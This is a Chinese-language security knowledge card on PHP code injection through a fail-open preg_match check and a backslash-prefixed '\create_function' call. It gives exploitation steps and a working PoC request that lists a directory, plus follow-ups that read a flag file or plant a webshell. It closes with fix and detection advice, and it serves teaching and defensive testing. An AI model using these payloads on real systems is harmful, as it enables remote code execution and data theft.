---
id: web-php-rce-preg-match-fail-open-backslash-create-function
title: preg_match 白名单失配即执行：`\create_function` 进入 else 分支，arg 闭合匿名函数体注入命令
type: scenario
domain: web
path: web/php/rce
technique: preg-match-allowlist-fail-open-backslash-create-function-injection
tags:
- web
- php
- rce
- create-function
- backslash
- preg-match
- code-injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1268
  verified_at: '2026-12-14T19:50:42+08:00'
  notes: 已对照原文与图01核对：preg_match('/^[a-z0-9_]*$/isD', action) 匹配则 show_source、不匹配则 $action('', $arg)，属失配即执行；action=\create_function 因反斜杠不在字符类而进入 else，PHP 解析为全局命名空间的同一函数；arg 以 } 闭合匿名函数体、/* 注释尾部，与原文 payload 一致。create_function 于 PHP 8.0 移除，卡内 PHP<8 前提为通用版本边界；原文未标注组件版本，affected_versions 省略正确。
url: /docs/web/php/rce/web-php-rce-preg-match-fail-open-backslash-create-function/
draft: false
kb_aliases:
- 反斜杠函数名绕过 preg_match
- \create_function
- create_function 两参数注入
- 匿名函数体闭合注入
- preg_match 失配执行
---

## 一句话结论

代码用 `preg_match('/^[a-z0-9_]*$/isD', $action)` 判断「是安全函数名则显示源码、否则执行 `$action('', $arg)`」，这是一个失配即执行的失败开放逻辑；把 `action` 设为带前导反斜杠的 `\create_function`（`\` 不在字符类中、正则不匹配）即可进入 else 分支，PHP 把 `\create_function` 解析为全局命名空间的同一函数，`arg` 用 `}` 闭合 `create_function` 拼出的匿名函数体后执行任意 PHP 代码。

## 原理

- **失败开放的校验逻辑**：`if (preg_match('/^[a-z0-9_]*$/isD', $action)) { show_source(__FILE__); } else { $action('', $arg); }` 的本意是「只允许安全名字，否则拒绝」，但实际写成了「匹配安全名字则显示源码，任何不匹配的输入都拿去调用」。校验的正则只允许字母数字下划线，正常函数名（如 `create_function`）会匹配并被拦截，而任何带非单词字符的名字都会落入执行分支。
- **前导反斜杠是合法函数名**：PHP 中 `\create_function` 表示全局命名空间中的 `create_function`，与不带反斜杠的调用等价；但字符串 `\create_function` 含 `\`，不匹配 `^[a-z0-9_]*$`，从而通过「失配 → 执行」路径。`/i` 大小写不敏感、`/s` 让点匹配换行、`/D` 禁止 `$` 匹配结尾换行，都不影响反斜杠。
- **create_function 是代码执行 sink**：`create_function($args, $code)` 在 PHP < 8 中把参数拼成 `function lambda($args) { $code }` 并 eval。调用形式为 `$action('', $arg)`，即 `$args` 为空、`$code` 为攻击者可控的 `arg`。
- **闭合函数体**：`arg = return 'peri0d';}var_dump(scandir('../'));/*` 拼进模板后变成 `function lambda() { return 'peri0d';}var_dump(scandir('../'));/* }`——第一个 `}` 提前闭合函数体，后续语句在全局执行，`/*` 注释掉 create_function 自动补的尾部 `}`，避免语法错误。
- **版本前提**：`create_function` 在 PHP 8.0 被移除，本链要求 PHP < 8。

## 触发条件

- 存在把用户输入当函数名直接调用（`$action(...)`/`call_user_func`/变量函数）的代码，且校验逻辑是「匹配则拦截、不匹配则执行」的失败开放形式。
- 目标 PHP < 8，`create_function` 可用。
- 调用点能控制两个参数（函数名与代码参数），或 `arg` 能进入 create_function 的 code 参数。
- 正则未对前导 `\` 做归一化（如 `ltrim($action, '\\')`）也未做 `function_exists` 白名单。

## 利用步骤

1. 审计源码确认 `preg_match('/^[a-z0-9_]*$/isD', $action)` 与 else 分支的 `$action('', $arg)`。
2. 确认 PHP 版本 < 8（`create_function` 存在）。
3. 构造 `arg`：以 `}` 开头闭合匿名函数体，写任意 PHP 代码，末尾 `/*` 注释掉剩余 `}`。
4. 发送 `action=\create_function&arg=return 'peri0d';}var_dump(scandir('../'));/*`，确认目录列举回显。
5. 把代码换成 `readfile('../flag')` 或一句话木马，读取目标文件/获取 shell。

## PoC

```http
GET /?action=%5Ccreate_function&arg=return%20'peri0d';%7Dvar_dump(scandir('../'));/* HTTP/1.1
Host: target
```

```php
// 等价于执行：
// function lambda() { return 'peri0d';}var_dump(scandir('../'));/* }
// 随后可换：
// action=\create_function&arg=}readfile('../flag');/*
```

## 变体与关联

- **同 sink 不同入口**：[[web-php-rce-create-function-callback-gadget]]（反序列化析构函数动态调用 create_function，八进制转义绕黑名单）；本卡的入口是 preg_match 失败开放 + 反斜杠函数名。
- **反斜杠绕过原理**：[[web-php-rce-call-user-func-leading-backslash-blacklist-bypass]]（in_array 精确黑名单 + call_user_func）；本卡是正则允许列表失配即执行的变体。
- **同类失败开放校验**：白名单正则不匹配时应 `die`/`return`，若把「不匹配」当作「允许」，任何非白名单输入都会进入危险分支。
- **边界**：PHP 8+（create_function 移除）、正则改为 `preg_match(...) || die`、或执行前对函数名做 `ltrim('\\')` 并校验 `function_exists` 时本链不成立。

## 检测与防御

- **修复**：校验失败必须拒绝（`if (!preg_match(...)) { die; }`）；不要把用户输入当函数名，使用硬编码白名单映射；必须动态调用时先 `ltrim($a, '\\')` 归一化再比对，并禁用 `create_function`（升级 PHP 8）。
- **检测**：请求参数中出现 `\create_function`、`%5Ccreate_function` 等前导反斜杠函数名；`arg` 中出现 `}`、`/*` 等闭合/注释序列；页面异常出现目录列举或文件内容。
- **测试侧提醒**：本卡为授权测试环境的利用方法，函数名与路径需按目标确认。
